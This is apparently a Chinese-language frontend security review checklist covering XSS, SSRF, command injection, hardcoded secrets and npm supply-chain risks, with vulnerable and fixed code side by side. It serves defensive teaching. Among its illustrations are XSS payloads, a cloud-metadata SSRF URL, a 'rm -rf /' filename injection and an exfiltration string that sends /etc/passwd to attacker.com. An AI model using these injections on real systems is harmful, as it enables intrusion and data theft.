# 前端安全检查（opc-sdd 版）

> 本文件是 `/cr` Phase 6 安全检查读取的规则清单，聚焦前端常见漏洞。
> 不覆盖后端安全（如 SQL 注入 / CSRF token 服务端校验等）。

## 目录

- [XSS（跨站脚本）](#xss跨站脚本)
- [SSRF（服务端请求伪造）](#ssrf服务端请求伪造)
- [命令注入](#命令注入)
- [硬编码密钥](#硬编码密钥)
- [依赖安全](#依赖安全)

---

## XSS（跨站脚本）

浏览器端执行未净化的用户输入是 Web 领域最常见的严重漏洞。前端框架默认会转义文本节点，但以下场景绕过框架保护：

### 1.1 `dangerouslySetInnerHTML` / `v-html` 必须经白名单过滤

React / Vue 都保留了"注入原始 HTML"的逃生舱。任何来自用户 / 服务端返回 / 第三方的 HTML 字符串在注入前必须经 DOMPurify 等白名单净化库处理。

```tsx
// 问题代码 - 直接注入富文本
function ArticleContent({ article }: { article: Article }) {
  return <div dangerouslySetInnerHTML={{ __html: article.body }} />
  // article.body 若含 <script> / <img onerror> 会执行
}

// 修复方向 - DOMPurify 净化后再注入
import DOMPurify from 'isomorphic-dompurify'

function ArticleContent({ article }: { article: Article }) {
  const clean = DOMPurify.sanitize(article.body, {
    ALLOWED_TAGS: ['p', 'br', 'strong', 'em', 'a', 'ul', 'ol', 'li'],
    ALLOWED_ATTR: ['href'],
  })
  return <div dangerouslySetInnerHTML={{ __html: clean }} />
}
```

### 1.2 SSR 注入点

服务端渲染时将用户数据内联到 HTML（比如 `<script>window.__DATA__=${JSON.stringify(data)}</script>`）可能造成 `</script>` 注入。必须用专门的 JSON-escape。

```tsx
// 问题代码
const html = `<script>window.__DATA__ = ${JSON.stringify(userData)}</script>`
// 如果 userData 含 "</script><script>alert(1)</script>" 就被截断注入

// 修复方向 - 转义特殊字符
import serialize from 'serialize-javascript'
const html = `<script>window.__DATA__ = ${serialize(userData)}</script>`

// 或用 Next.js / Remix 内建的 script 注入 API（自动转义）
```

### 1.3 `href` / `src` 的 URL 注入

用户控制的 URL 直接作为 `<a href>` / `<iframe src>` / `window.location.href` 的值，可能被写成 `javascript:` / `data:` 协议的 payload。

```tsx
// 问题代码
<a href={user.website}>主页</a>
// user.website = "javascript:alert(document.cookie)"

// 修复方向 - 协议白名单
function sanitizeUrl(url: string): string | null {
  try {
    const parsed = new URL(url)
    if (!['http:', 'https:', 'mailto:'].includes(parsed.protocol)) {
      return null
    }
    return parsed.toString()
  } catch {
    return null
  }
}

const safeUrl = sanitizeUrl(user.website)
{safeUrl && <a href={safeUrl} rel="noopener noreferrer" target="_blank">主页</a>}
```

### 1.4 禁止 `eval` / `new Function` / `setTimeout(string)`

这些 API 把字符串当代码执行，用户输入只要能进入参数就形成 RCE。

```javascript
// 问题代码
const formula = params.get('formula')   // 来自 URL
const result = eval(formula)            // 用户输入 = 任意 JS 代码执行

// 修复方向 - 用专门的表达式解析库（mathjs / expr-eval 等）
import { evaluate } from 'mathjs'
const result = evaluate(formula, { /* 变量作用域 */ })
// mathjs 禁用函数定义 / import 等危险特性，安全可控
```

### 1.5 Content Security Policy（CSP）

即使代码层有漏洞，CSP 能作为纵深防御兜底。生产环境必须配置 CSP 头：

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-<random>';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: https:;
  connect-src 'self' https://api.example.com;
  frame-ancestors 'none';
```

---

## SSRF（服务端请求伪造）

SSR 框架（Next.js / Nuxt / Remix）中，当服务端按用户输入的 URL 发起请求时，攻击者可能利用服务器作为跳板访问内网 / 云元数据端点（`169.254.169.254` 拿 AWS IAM 凭据）。

### 2.1 URL 参数必须白名单

```typescript
// 问题代码 - Next.js API route
// pages/api/proxy.ts
export default async function handler(req, res) {
  const { url } = req.query
  const r = await fetch(url)   // 用户可请求 http://169.254.169.254/latest/meta-data/
  res.send(await r.text())
}

// 修复方向 - 域名白名单
const ALLOWED_HOSTS = new Set([
  'api.example.com',
  'cdn.example.com',
])

export default async function handler(req, res) {
  const { url } = req.query
  let parsed: URL
  try {
    parsed = new URL(url)
  } catch {
    return res.status(400).json({ error: 'invalid url' })
  }

  if (!['http:', 'https:'].includes(parsed.protocol)) {
    return res.status(400).json({ error: 'protocol not allowed' })
  }
  if (!ALLOWED_HOSTS.has(parsed.hostname)) {
    return res.status(400).json({ error: 'host not allowed' })
  }

  const r = await fetch(parsed.toString())
  res.send(await r.text())
}
```

### 2.2 防护清单

- 协议白名单：仅 `http:` / `https:`（禁 `file:` / `gopher:` / `ftp:`）
- 主机白名单：优于黑名单——攻击者能用 DNS rebinding / IPv6 / short IP 绕过黑名单
- 禁止内网 IP 段：`127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.0.0/16`、`fd00::/8`
- 禁止 redirect：攻击者可能让白名单域重定向到内网
- 请求超时 + 响应大小限制

---

## 命令注入

命令注入主要出现在 SSR / CLI 工具 / build 脚本中。前端纯 SPA 项目通常不涉及，但以下场景需注意：

### 3.1 `child_process.exec` / `execSync` 拼接用户输入

```javascript
// 问题代码
import { exec } from 'child_process'

// 某 Next.js API route 的文件处理
export default function handler(req, res) {
  const { filename } = req.body
  exec(`convert ${filename} output.png`, (err, stdout) => {
    // filename = "a.png; rm -rf /" 会执行 rm -rf /
    res.send(stdout)
  })
}

// 修复方向 - 用 spawn + 参数数组（不走 shell）
import { spawn } from 'child_process'
import path from 'path'

export default function handler(req, res) {
  const { filename } = req.body

  // 1. 严格校验输入
  if (!/^[a-zA-Z0-9_\-.]+$/.test(filename)) {
    return res.status(400).json({ error: 'invalid filename' })
  }

  // 2. resolve 后确认在允许目录内
  const safePath = path.resolve('/uploads', filename)
  if (!safePath.startsWith('/uploads/')) {
    return res.status(400).json({ error: 'path traversal' })
  }

  // 3. spawn + 参数数组，不走 shell 解析
  const proc = spawn('convert', [safePath, 'output.png'])
  // ...
}
```

### 3.2 禁止 `eval` 执行 shell-like 字符串

Node.js 中 `new Function(userInput)()` 等同于 RCE。即使是"构建脚本"里也不要这么写——npm 供应链攻击 / malicious dependencies 会利用这类漏洞扩散。

### 3.3 环境变量拼接同样危险

```javascript
// 问题代码 - 环境变量可能被 .env 污染或 CI 注入
exec(`curl ${process.env.WEBHOOK_URL}`)
// WEBHOOK_URL = "https://evil.com; curl attacker.com/$(cat /etc/passwd)"

// 修复方向 - spawn + 参数数组
spawn('curl', [process.env.WEBHOOK_URL])
// 或更严格地验证 URL 格式
```

---

## 硬编码密钥

### 4.1 源码中的密钥 / Token / 连接串

```javascript
// 问题代码
const API_KEY = 'sk-proj-xxxxxxxxxxxx'
const DB_URL = 'postgres://admin:hunter2@prod.db:5432/app'
const SENTRY_DSN = 'https://abc123@sentry.io/456'

// 修复方向
const API_KEY = process.env.API_KEY             // 服务端
const PUBLIC_SENTRY_DSN = process.env.NEXT_PUBLIC_SENTRY_DSN  // 客户端
// DB_URL 永远不应出现在前端代码
```

**扫描关键词**：

- `API_KEY`、`_SECRET`、`PASSWORD`、`PRIVATE_KEY`、`TOKEN`
- 私钥内容（`-----BEGIN PRIVATE KEY-----` / `-----BEGIN RSA PRIVATE KEY-----`）
- 连接字符串（`mysql://`、`postgres://`、`mongodb://`、`redis://`）
- 云平台 token（`AKIA` 开头的 AWS access key、`ghp_` 开头的 GitHub PAT）

### 4.2 `NEXT_PUBLIC_*` / `VITE_PUBLIC_*` 前缀的陷阱

Next.js / Vite 会把带 `PUBLIC` 前缀的环境变量注入客户端 bundle。**任何放进 `NEXT_PUBLIC_*` 的值等于放在公网**。

```bash
# 问题 .env
NEXT_PUBLIC_DATABASE_PASSWORD=hunter2   # 客户端可见！
NEXT_PUBLIC_STRIPE_SECRET_KEY=sk_xxx    # 致命错误

# 正确做法
DATABASE_PASSWORD=hunter2               # 仅服务端
NEXT_PUBLIC_STRIPE_PUBLISHABLE_KEY=pk_xxx  # 客户端可见的 publishable key
STRIPE_SECRET_KEY=sk_xxx                # 仅服务端
```

### 4.3 `.env` 未加入 `.gitignore`

```
# .gitignore 必须包含
.env
.env.local
.env.*.local
```

如果历史 commit 中曾 push 过 `.env`，即使后续删除，git history 中仍可访问。必须：

1. 立即 rotate 所有泄露的密钥
2. 用 `git filter-repo` 或 BFG Repo-Cleaner 清理 git history
3. force push（需团队协调）

### 4.4 日志中的敏感数据

```javascript
// 问题代码
logger.info('User login', { email, password: req.body.password })
console.log('API response:', response)   // response 可能含 token

// 修复方向
logger.info('User login', { userId, email: maskEmail(email) })
// 按字段白名单记录，默认不打印整个对象
```

### 4.5 错误信息不应泄露内部细节

```typescript
// 问题代码 - 错误 stack 返给用户
export default function handler(req, res) {
  try {
    // ...
  } catch (err) {
    res.status(500).json({ error: err.stack })
    // 泄露文件路径、Node 版本、依赖版本等攻击者情报
  }
}

// 修复方向
export default function handler(req, res) {
  try {
    // ...
  } catch (err) {
    logger.error('handler failed', err)  // 内部记录详情
    res.status(500).json({ error: 'internal server error' })
  }
}
```

---

## 依赖安全

前端生态的供应链攻击（typosquatting / malicious update / dependency confusion）在过去几年多次发生（`event-stream`、`ua-parser-js`、`colors.js` 等真实案例）。

### 5.1 引入新依赖前的尽职调查

审查新依赖时至少确认：

- **npm audit 状态**：`npm audit` 或 `pnpm audit` 无高危漏洞
- **周下载量**：过低的包（< 1000/周）风险更高
- **最近发布时间**：长期无更新（> 2 年）的包可能不维护
- **维护者数量**：单人维护的包被账号劫持风险高
- **源码体量合理**：一个"格式化字符串"的包如果有 5MB 代码需警惕
- **是否有可疑 post-install hook**：`postinstall` 脚本会在 `npm install` 时自动执行，恶意包常用此入口

### 5.2 仅从官方 registry 拉包

```bash
# 问题 - 项目根目录的 .npmrc 指向陌生 registry
registry=http://evil-mirror.example.com/

# 正确 - 使用官方 registry（或项目审核过的镜像）
registry=https://registry.npmjs.org/
# 或中国大陆开发可用官方认可的镜像
registry=https://registry.npmmirror.com/
```

### 5.3 锁文件（lock file）必须提交

`package-lock.json` / `yarn.lock` / `pnpm-lock.yaml` 是确定性安装的唯一保证。没有 lock 文件时 `^1.0.0` 可能解析成 `1.5.0`（含漏洞版本），有 lock 文件则锁定具体 hash。

### 5.4 定期跑 `npm audit` / Dependabot

```bash
# 本地检查
npm audit
npm audit fix                    # 自动修复不含 breaking 的漏洞
npm audit fix --force            # 含 breaking 的修复（需人工 review）

# CI 集成
# GitHub 可启用 Dependabot 自动 PR 升级有漏洞的依赖
```

### 5.5 dependency confusion 防护

如果项目使用私有 npm scope（如 `@mycompany/utils`），必须在 `.npmrc` 声明该 scope 的 registry，避免攻击者在公共 registry 抢注同名包：

```
# .npmrc
@mycompany:registry=https://npm.internal.example.com/
```

否则 `npm install @mycompany/utils` 可能从公共 registry 下载到恶意同名包（"dependency confusion" 攻击）。

### 5.6 CSP 与 SRI

对 CDN 加载的第三方脚本（如 analytics、SDK），使用 Subresource Integrity 指纹校验：

```html
<script
  src="https://cdn.example.com/lib.js"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"
></script>
```

即使 CDN 被攻陷，篡改后的 hash 不匹配，浏览器会拒绝执行。
